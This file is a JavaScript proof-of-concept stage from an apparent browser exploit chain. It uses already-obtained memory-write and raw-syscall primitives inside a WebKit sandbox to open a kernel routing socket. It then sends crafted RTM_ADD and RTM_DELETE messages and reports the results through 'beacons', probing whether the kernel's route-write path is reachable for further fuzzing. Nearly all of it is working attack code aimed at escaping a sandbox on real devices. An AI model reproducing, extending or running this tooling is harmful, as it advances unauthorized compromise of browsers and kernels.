// RTM_ADD GATE test (WebKit sandbox). Decides rtsock write-path reachability:
// route_output requires priv_check(PRIV_NET_ROUTE=396) for non-GET (RTM_ADD/CHANGE/DELETE);
// RTM_GET skips it. The skill only ever proved RTM_GET reachable. This sends a WELL-FORMED
// RTM_ADD for RFC5737 TEST-NET-1 (192.0.2.0/24) via a loopback gateway (cannot disturb real
// routing or the bench link), then RTM_DELETE to clean up. No malformed sa_len -> no parse-panic.
//   write(fd,msg) ret == msglen (>0)  => priv passed, route inserted => WRITE-PATH REACHABLE (fuzz viable)
//   write(fd,msg) ret == -1           => likely EPERM (priv-gated) => write-path CLOSED
// Beacons: RTADD.

const SYS_SOCKET = 0x61, SYS_WRITE = 4, SYS_CLOSE = 6, SYS_GETPID = 0x14;
const AF_ROUTE = 17, SOCK_RAW = 3, AF_INET_V = 2;
const RTM_VERSION = 5, RTM_ADD = 1, RTM_DELETE = 2;
const RTA_DST = 1, RTA_GATEWAY = 2, RTA_NETMASK = 4;
const RTF = 0x803;        // RTF_UP|RTF_GATEWAY|RTF_STATIC
const HDR = 0x98;         // sizeof(struct rt_msghdr)
const TOTAL = HDR + 48;   // + dst + gw + netmask (16 each)

function sc(id, a = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: a }; }

function wsin(m, off, a) {           // sockaddr_in (16B) into msg at off; buffer pre-zeroed
  write8(m + off, 16); write8(m + off + 1, AF_INET_V);
  write8(m + off + 4, a[0]); write8(m + off + 5, a[1]); write8(m + off + 6, a[2]); write8(m + off + 7, a[3]);
}
function rtmsg(mtype) {
  const m = malloc(TOTAL + 0x20);
  for (let o = 0; o < TOTAL + 0x20; o++) write8(m + o, 0);
  write8(m + 0, TOTAL & 0xff); write8(m + 1, (TOTAL >> 8) & 0xff);   // rtm_msglen
  write8(m + 2, RTM_VERSION); write8(m + 3, mtype);                  // version, type
  write8(m + 8, RTF & 0xff); write8(m + 9, (RTF >> 8) & 0xff);       // rtm_flags
  write8(m + 12, RTA_DST | RTA_GATEWAY | RTA_NETMASK);               // rtm_addrs
  write8(m + 20, 0x78); write8(m + 21, 0x56);                        // rtm_seq
  wsin(m, HDR + 0, [192, 0, 2, 0]);                                  // dst  192.0.2.0
  wsin(m, HDR + 16, [127, 0, 0, 1]);                                // gw   127.0.0.1
  wsin(m, HDR + 32, [255, 255, 255, 0]);                            // mask /24
  return m;
}

let st = null;

function poc_run() {
  const calls = []; let slot = 1; const push = (c) => { calls.push(c); return slot++; };
  const madd = rtmsg(RTM_ADD), mdel = rtmsg(RTM_DELETE);
  const sock = sc(SYS_SOCKET, [AF_ROUTE, SOCK_RAW, 0]); sock.socket = true; const sl_sock = push(sock);
  const wadd = sc(SYS_WRITE, [0, madd, TOTAL]);
  const wdel = sc(SYS_WRITE, [0, mdel, TOTAL]);
  const cl = sc(SYS_CLOSE, [0]);
  sock.forward = [{ to: wadd, arg: 0 }, { to: wdel, arg: 0 }, { to: cl, arg: 0 }];
  const sl_add = push(wadd);
  const sl_del = push(wdel);
  push(cl);
  const sl_live = push(sc(SYS_GETPID, []));
  st = { sl_sock, sl_add, sl_del, sl_live };
  return calls;
}

function R(i) { return stage_view.getInt32(RESULT_OFF + i * 8, true); }

function poc_main() {
  if (!st) { beacon('RTADD', 'state missing'); flush_beacons(); return; }
  const sock = R(st.sl_sock), add = R(st.sl_add), del = R(st.sl_del), live = R(st.sl_live);
  const verdict = sock < 0
    ? 'AF_ROUTE socket FAILED (fd<0) -> rtsock unreachable from WebKit sandbox'
    : add > 0
      ? 'PERMITTED (priv passed, route inserted) -> WRITE-PATH REACHABLE, fuzz viable'
      : 'socket OK but RTM_ADD=-1 (EPERM, priv 396 not held) -> write-path CLOSED';
  beacon('RTADD', `fd=${sock} add=${add} del=${del} live=${live} :: ${verdict}`);
  flush_beacons();
}
